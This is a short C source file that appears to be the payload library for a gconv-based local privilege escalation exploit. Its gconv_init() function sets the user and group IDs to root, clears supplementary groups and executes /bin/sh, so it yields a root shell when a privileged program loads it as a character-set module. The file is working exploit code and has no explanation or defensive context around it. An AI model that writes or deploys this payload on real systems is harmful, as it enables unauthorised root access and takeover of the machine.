#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <grp.h> // setgroups() is inside
void gconv() {}

void gconv_init() {
    setuid(0);
    setgid(0);
    setgroups(0, NULL); // int setgroups(size_t size, const gid_t *list);

    execve("/bin/sh", NULL, NULL);
}
